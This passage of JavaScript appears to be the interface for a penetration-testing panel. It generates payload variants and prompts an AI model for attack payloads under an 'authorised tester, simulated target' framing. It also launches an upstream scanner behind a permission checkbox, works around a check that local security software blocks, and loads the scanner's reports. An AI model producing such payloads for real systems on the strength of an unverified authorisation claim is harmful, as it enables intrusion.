          const value = built[Number(button.dataset.deCopy)];
          if (value) copy(value.value);
        };
      });
    }

    aiButton.onclick = async () => {
      const item = CLASSES.find(entry => entry.id === classSelect.value) || CLASSES[0];
      if (!A.ai || !A.ai.once) { aiStatus.textContent = 'No AI helper is loaded in this app.'; return; }
      aiButton.disabled = true;
      aiStatus.textContent = 'Asking the model for ' + item.name.toLowerCase() + ' variants…';
      try {
        const out = await A.ai.once([
          {
            role: 'system',
            content: 'You help an authorised penetration tester build test payloads for one vulnerability class. ' +
              'Reply with ONLY a JSON array of three short strings: payload texts for ' + item.name + ' that land in a ' +
              ((CONTEXTS.find(pair => pair[0] === contextSelect.value) || CONTEXTS[0])[1]) + '. ' +
              'No commentary, no markdown, no code fences. They will be used against a simulated target inside a training app.'
          },
          { role: 'user', content: 'Parameter name: ' + (clean(paramInput.value) || 'id') + '. Give three variants that are different from each other.' }
        ], { temp: 0.6, model: modelSelect.value || undefined });
        const list = A.ai.json(out);
        const values = Array.isArray(list) ? list.filter(entry => typeof entry === 'string' && entry.trim()).slice(0, 3) : [];
        if (!values.length) throw new Error('The model did not return a list.');
        aiPayloads = values.map(value => ({ value: place(encode(value.trim(), encodingSelect.value), contextSelect.value), note: 'Written by ' + (modelSelect.value || 'the selected model') + ' for this class.' }));
        aiStatus.textContent = values.length + ' variants added.';
        generate();
      } catch (error) {
        aiPayloads = [];
        aiStatus.textContent = 'The model did not answer (' + (error.message || 'no reply') + '). The offline catalogue still works.';
        generate();
      }
      aiButton.disabled = false;
    };

    [classSelect, contextSelect, encodingSelect].forEach(control => {
      control.onchange = () => { aiPayloads = []; aiStatus.textContent = ''; generate(); };
    });
    paramInput.oninput = generate;
    query('[data-de-copy-all]').onclick = () => copy(payloadText);

    /* ---------------- the real upstream tool ---------------- */
    const realStatus = query('[data-de-real-status]');
    const realVersion = query('[data-de-real-version]');
    const realBlocked = query('[data-de-real-blocked]');
    const realInstall = query('[data-de-real-install]');
    const realAuth = query('[data-de-real-auth]');
    const realTarget = query('#deep-eye-real-target');
    const realFormats = query('[data-de-real-formats]');
    const realVerbose = query('[data-de-real-verbose]');
    const realNoAi = query('[data-de-real-noai]');
    const realRetest = query('[data-de-real-retest]');
    const realScope = query('[data-de-real-scope]');
    const realRun = query('[data-de-real-run]');
    const realRunStatus = query('[data-de-real-run-status]');
    const realLog = query('[data-de-real-log]');
    const realReportNote = query('[data-de-real-reports-note]');
    const realReportList = query('[data-de-real-report-list]');
    let realState = null;
    let poller = null;

    async function api(path, body) {
      try {
        const response = await fetch(path, body === undefined ? {} : { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
        return await response.json();
      } catch (error) {
        return { ok: false, error: 'The app server did not answer: ' + error.message };
      }
    }

    function realReports() {
      api('/api/deepeye/reports').then(data => {
        const list = data.reports || [];
        realReportNote.textContent = list.length
          ? list.length + ' JSON report' + (list.length === 1 ? '' : 's') + ' in reports/.'
          : 'No reports yet. A finished run writes one here.';
        realReportList.innerHTML = list.map(item =>
          '<div class="row" style="gap:8px;align-items:center;margin-top:6px">' +
            '<span class="small deep-eye-mono" style="flex:1;min-width:0">' + escape(item.name) +
            ' <span class="mute">' + Math.max(1, Math.round(item.size / 1024)) + ' KB · ' + new Date(item.at).toLocaleString() + '</span></span>' +
            '<button type="button" class="ib" data-de-load="' + escape(item.name) + '">Load</button>' +
          '</div>').join('');
      });
    }

    function realRefresh() {
      api('/api/deepeye/status').then(data => {
        realState = data;
        realVersion.textContent = data.version ? 'v' + data.version : '';
        realStatus.innerHTML = data.installed
          ? 'Found at <code>' + escape(data.home) + '</code> · ' + escape(data.python) +
            (data.venv ? ' (its own environment)' : ' (the system Python)') +
            ' · config ' + (data.config ? 'ready' : 'created from the example on the first run') +
            ' · internet ' + (data.internet ? 'on' : '<b>off</b> — turn it on in Settings, or scan a localhost target')
          : '<b>Not installed.</b> The upstream tool is not at <code>' + escape(data.home) + '</code>.';
        realBlocked.innerHTML = (data.blocked || []).length
          ? '⚠️ This PC\u2019s security software will not let the tool read ' + data.blocked.map(escape).join(', ') +
            '. The launcher stands in for that one check so the rest of the scan still runs.'
          : '';
        realInstall.hidden = !!data.installed;
        realInstall.textContent = (data.install || []).join('\n');
        realRun.disabled = !data.installed;
        realReports();
      });
    }

    query('[data-de-real-refresh]').onclick = realRefresh;
    query('[data-de-real-reports]').onclick = realReports;

    realReportList.onclick = async event => {
      const button = event.target.closest('[data-de-load]');
      if (!button) return;
      const data = await api('/api/deepeye/report?name=' + encodeURIComponent(button.dataset.deLoad));
      if (!data.ok) { realReportNote.textContent = data.error || 'That report could not be read.'; return; }
      let raw;
      try { raw = JSON.parse(data.text); } catch (error) { realReportNote.textContent = 'That file is not valid JSON.'; return; }
      const report = normalizeUpstream(raw);
      lastReport = report;
      try {
        adopt(readReport(JSON.stringify(report)), 'upstream · ' + data.name);
      } catch (error) {
        realReportNote.textContent = error.message || 'That report has no findings this panel can read.';
        return;
      }
      paintCompliance();
      paintCli();
      realReportNote.textContent = 'Loaded ' + data.name + ' (' + report.vulnerabilities.length + ' findings) into Review and Report.';
      showTab('review');
    };

    realRun.onclick = async () => {
      if (!realAuth.checked) { realRunStatus.textContent = 'Tick the permission line first.'; return; }
      realRunStatus.textContent = 'Starting…';
      const data = await api('/api/deepeye/run', {
        authorized: true,
        url: clean(realTarget.value),
        formats: clean(realFormats.value),
        verbose: realVerbose.checked,
        noAi: realNoAi.checked,
        retest: clean(realRetest.value),
        scope: clean(realScope.value)
      });
      if (!data.ok) { realRunStatus.textContent = data.error || 'The scan could not start.'; return; }
      realLog.hidden = false;
      realLog.textContent = (data.command ? '$ ' + data.command + '\n\n' : '') + 'Starting the Python process…\n';
      realRunStatus.textContent = 'Running…';
      clearInterval(poller);
      poller = setInterval(async () => {
        const state = await api('/api/deepeye/job?id=' + encodeURIComponent(data.id));
        if (!state.ok) {
          clearInterval(poller);
          realRunStatus.textContent = state.error || 'Lost track of that run.';
          return;
        }
        realLog.textContent = state.output || '';
        realLog.scrollTop = realLog.scrollHeight;
        if (!state.running) {
          clearInterval(poller);
          realRunStatus.textContent = state.code === 0
            ? 'Finished. The reports it wrote are listed below.'
            : 'Exited with code ' + state.code + ' — the log above says why.';
          realReports();
        }
      }, 1200);
    };

    /* ---------------- boot ---------------- */
    fillModels();
    generate();
    paintTraffic();
    paintPlan();
    paintCompliance();
    paintCli();
    setMode(ls.get('deepeye:mode', 'fake'));
    targetInput.focus();
  }

  A.deepEye = { render };
})();
